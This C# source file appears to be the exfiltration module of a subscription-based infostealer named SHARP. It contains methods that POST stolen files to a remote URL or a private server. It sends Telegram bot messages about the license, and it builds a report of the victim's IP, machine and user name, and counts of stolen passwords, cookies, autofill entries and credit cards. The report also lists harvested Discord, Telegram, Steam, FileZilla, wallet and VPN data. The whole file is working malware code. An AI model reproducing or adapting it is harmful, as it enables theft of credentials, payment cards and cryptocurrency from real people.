using System;
using System.Net;
using System.Net.Http;
using System.Net.Http.Headers;
using System.Text;
using System.Threading.Tasks;

namespace SHARP
{
    public class SenderAPI
    {
        public static async Task TGotstuk(byte[] file, string filename, string contentType, string url, string apiKey)
        {
            string SecretKey = "gggf980fd98f98fd980fd890f98f09f08fd980fd909uitu94U098089U4TJ908ERGJ098R089GAR09G90ADRG098AR089GR908GAD90RG";
            if (apiKey != SecretKey)
            {
                Environment.Exit(0);
            }

            try
            {
                ServicePointManager.SecurityProtocol = SecurityProtocolType.Tls12 | SecurityProtocolType.Tls11 | SecurityProtocolType.Tls;
                WebClient webClient = new WebClient
                {
                    Proxy = null
                };

                string text = "------------------------" + DateTime.Now.Ticks.ToString("x");
                webClient.Headers.Add("Content-Type", "multipart/form-data; boundary=" + text);
                string @string = webClient.Encoding.GetString(file);
                string s = string.Format("--{0}\r\nContent-Disposition: form-data; name=\"document\"; filename=\"{1}\"\r\nContent-Type: {2}\r\n\r\n{3}\r\n--{0}--\r\n", new object[]
                {
            text,
            filename,
            contentType,
            @string
                });
                byte[] bytes = webClient.Encoding.GetBytes(s);
                webClient.UploadData(url, "POST", bytes);
            }
            catch (Exception ex)
            {
                Console.WriteLine(ex.Message);
            }
        }

        public static async Task MyPrivateServerOtstuk(string apiUrl, string fileName, byte[] fileData)
        {
            using (var client = new HttpClient())
            {
                var content = new MultipartFormDataContent();

                var fileContent = new ByteArrayContent(fileData);
                fileContent.Headers.ContentType = new MediaTypeHeaderValue("application/octet-stream");
                content.Add(fileContent, "file", fileName);

                var response = await client.PostAsync(apiUrl, content);

                if (response.IsSuccessStatusCode) { return; }
                else { return; }
            }
        }






        public static async Task SubError()
        {
            HttpClient httpClient = new HttpClient();

            string apiUrl = $"https://api.telegram.org/bot{Config.token}/sendMessage";

            string userId = Config.id;

            string messageText = string.Empty;

            if (Config.language == "ru")
            {
                messageText = "Ваша подписка закончилась :(\nОбратитесь: t.me/CoderSharp";
            }
            else
            {
                messageText = "Your subscription has ended :(\nFraternize: t.me/CoderSharp";
            }

            string json_data = $@"{{
            ""chat_id"": {userId},
            ""text"": ""{messageText}""
        }}";

            await httpClient.PostAsync(apiUrl, new StringContent(json_data, Encoding.UTF8, "application/json"));
        }


        public static string Caption()
        {
            string caption =
                          "\nPC USER INFORMATION:" +
                          "\n    👁 " + "<code>" + Help.IP + "</code>" + " " + Counting.country +
                          "\n    👤 " + Environment.MachineName + " | " + Environment.UserName +
                          "\n    ⚙️ " + "<code>" + SystemInfo.GetSystemVersion() + "</code>" +
                          "\nBASIC INFORMATION:" +
                          "\n    Passwords - " + "<code>" + Counting.Passwords + "</code>" +
                          "\n    AutoFiles - " + "<code>" + Counting.AutoFill + "</code>" +
                          "\n    Cookies - " + "<code>" + Counting.Cookies + "</code>" +
                          "\n    CC - " + "<code>" + Counting.cc + "</code>" +
                          "\n GRABBED SOFTWARE:" +
                          (Counting.ds > 0 ? $"\n    ✅Discord (<b>{Counting.ds}</b>)" : "") +
                          (Counting.jabber > 0 ? "\n    ✅Jabber" : "") +
                          (Counting.totalcmd > 0 ? "\n    ✅TotalCommander" : "") +
                          (Counting.Wallets > 0 ? "\n    ✅Wallets" + " ( " + StartWallets.getAllWallets() + " ) ": "") +
                          (Counting.Telegram > 0 ? "\n    ✅Telegram" : "") +
                          (Counting.FileZilla > 0 ? "\n    ✅FileZilla" + " (" + Counting.FileZilla + ")" : "") +
                          (Counting.Steam > 0 ? "\n    ✅Steam" : "") +
                          (Counting.NordVPN > 0 ? "\n    ✅NordVPN" : "") +
                          (Counting.cgv > 0 ? "\n    ✅CyberGhostVPN" : "") +
                          (Counting.express > 0 ? "\n    ✅ExpressVPN" : "") +
                          (Counting.pia > 0 ? "\n    ✅PiaVPN" : "") +
                          (Counting.OpenVPN > 0 ? "\n    ✅OpenVPN" : "") +
                          (Counting.ProtonVPN > 0 ? "\n    ✅ProtonVPN" : "") +
                          "\n DOMAINS DETECTED:" +
                          "\n - " + Help.GetDomainDetect(Help.ExploitDir + "\\");
            return caption;
        }
    }
}
